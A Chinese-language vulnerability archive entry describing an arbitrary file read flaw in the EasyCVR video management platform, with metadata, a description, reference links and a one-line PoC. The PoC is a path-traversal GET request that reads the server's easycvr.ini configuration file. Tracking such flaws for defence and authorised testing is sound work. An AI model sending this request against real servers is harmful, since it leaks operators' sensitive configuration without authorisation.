---
title: EasyCVR-视频管理平台 mediaserverlogs 任意文件读取漏洞
cve: ''
severity: 高危
type: 任意文件读取
vendor: ''
product: EasyCVR
published: '2024-12-06'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8566.html
biupoc_url: https://poc.biu.life/ti/q-2OtIxsQSkSSKwObvjHfGEwi8sZd_oSjdTvIW5l2b_W5ncMo-yiQO0acLILHbWbXiCFa4GeunCNjb1IGJVMHOivTs8J4brGFsk66SF9yIOa-9J4Sg5Q5QyxHfW6Gw
references:
- https://www.ddpoc.com/DVB-2024-8566.html
- https://github.com/adysec/POC/blob/main/wpoc/EasyCVR/EasyCVR%E8%A7%86%E9%A2%91%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0taillog%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/m0_63512120/article/details/144589838
- https://pentest-tools.com/vulnerabilities-exploits/easycvr-video-management-arbitrary-file-read_26007
- https://zhousa.com/archives/71388.html
---

# EasyCVR-视频管理平台 mediaserverlogs 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/q-2OtIxsQSkSSKwObvjHfGEwi8sZd_oSjdTvIW5l2b_W5ncMo-yiQO0acLILHbWbXiCFa4GeunCNjb1IGJVMHOivTs8J4brGFsk66SF9yIOa-9J4Sg5Q5QyxHfW6Gw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：任意文件读取
- **影响产品**：EasyCVR
- **收录日期**：2024-12-06
- **PoC 状态**：Public

## 描述

EasyCVR智能边缘网关是TSINGSEE青犀视频旗下一款软硬一体的产品，可提供多协议的设备接入、采集、AI智能检测、处理、分发等服务。通过对视频监控场景中的人、车、物等进行AI检测与抓拍，对异常情况进行智能提醒和通知，EasyCVR-视频管理平台mediaserverlogs 存在任意文件读取漏洞，攻击者可读取远程读取服务器内部敏感配置文件造成信息泄露

## PoC

```http
GET /taillog/mediaserverlogs/..%5Ceasycvr.ini HTTP/1.1
```

独立文件：[`pocs/2024/2024_easycvr-视频管理平台-mediaserverlogs-任意文件读取漏洞.http`](../../pocs/2024/2024_easycvr-视频管理平台-mediaserverlogs-任意文件读取漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-8566.html
- https://github.com/adysec/POC/blob/main/wpoc/EasyCVR/EasyCVR%E8%A7%86%E9%A2%91%E7%AE%A1%E7%90%86%E5%B9%B3%E5%8F%B0taillog%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://blog.csdn.net/m0_63512120/article/details/144589838
- https://pentest-tools.com/vulnerabilities-exploits/easycvr-video-management-arbitrary-file-read_26007
- https://zhousa.com/archives/71388.html
